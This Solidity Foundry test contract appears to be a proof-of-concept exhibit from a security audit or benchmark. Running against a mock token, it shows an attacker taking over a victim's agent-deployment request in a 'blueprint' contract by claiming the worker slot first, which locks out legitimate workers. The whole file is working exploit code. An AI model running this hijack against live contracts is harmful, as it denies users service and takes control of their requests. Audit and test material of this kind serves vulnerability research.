// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));

        // Max-fee regime
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        _runVariant("max", 100e18, bytes32(uint256(1)));

        // Dust-fee regime
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        _runVariant("dust", 1e18, bytes32(uint256(2)));
    }

    function _runVariant(string memory label, uint256 cost, bytes32 seed) private {
        address victim = address(uint160(uint256(keccak256(abi.encode(seed, "victim")))));
        address controlVictim = address(uint160(uint256(keccak256(abi.encode(seed, "control")))));
        address worker1 = address(uint160(uint256(keccak256(abi.encode(seed, "worker1")))));
        address worker2 = address(uint160(uint256(keccak256(abi.encode(seed, "worker2")))));
        address attacker = address(uint160(uint256(keccak256(abi.encode(seed, "attacker")))));

        _fundAndApprove(controlVictim, cost);
        _fundAndApprove(victim, cost);

        // Control request: a legitimate worker can claim it before the attack.
        bytes32 controlProject = keccak256(abi.encode(seed, "controlProject"));
        vm.prank(controlVictim);
        bytes32 controlReq = blueprint.createAgentWithToken(
            controlProject, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        vm.prank(worker1);
        bool okBefore = _probe(
            string.concat("claim_", label),
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (controlProject, controlReq))
        );
        assertTrue(okBefore, "control claim failed");

        // Victim request with dummy worker address.
        bytes32 victimProject = keccak256(abi.encode(seed, "victimProject"));
        vm.prank(victim);
        bytes32 victimReq = blueprint.createAgentWithToken(
            victimProject, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        // Attacker claims the victim's request and becomes the assigned worker.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(victimProject, victimReq);
        (, address deployWorker) = blueprint.requestDeploymentStatus(victimReq);
        assertEq(deployWorker, attacker, "attacker did not become worker");

        // A fresh legitimate worker can no longer claim the victim's request.
        vm.prank(worker2);
        bool okAfter = _probe(
            string.concat("claim_", label),
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (victimProject, victimReq))
        );
        assertFalse(okAfter, "fresh worker claim should revert");
    }

    function _fundAndApprove(address user, uint256 amount) private {
        mockToken.mint(user, amount);
        vm.prank(user);
        mockToken.approve(address(blueprint), amount);
    }
}
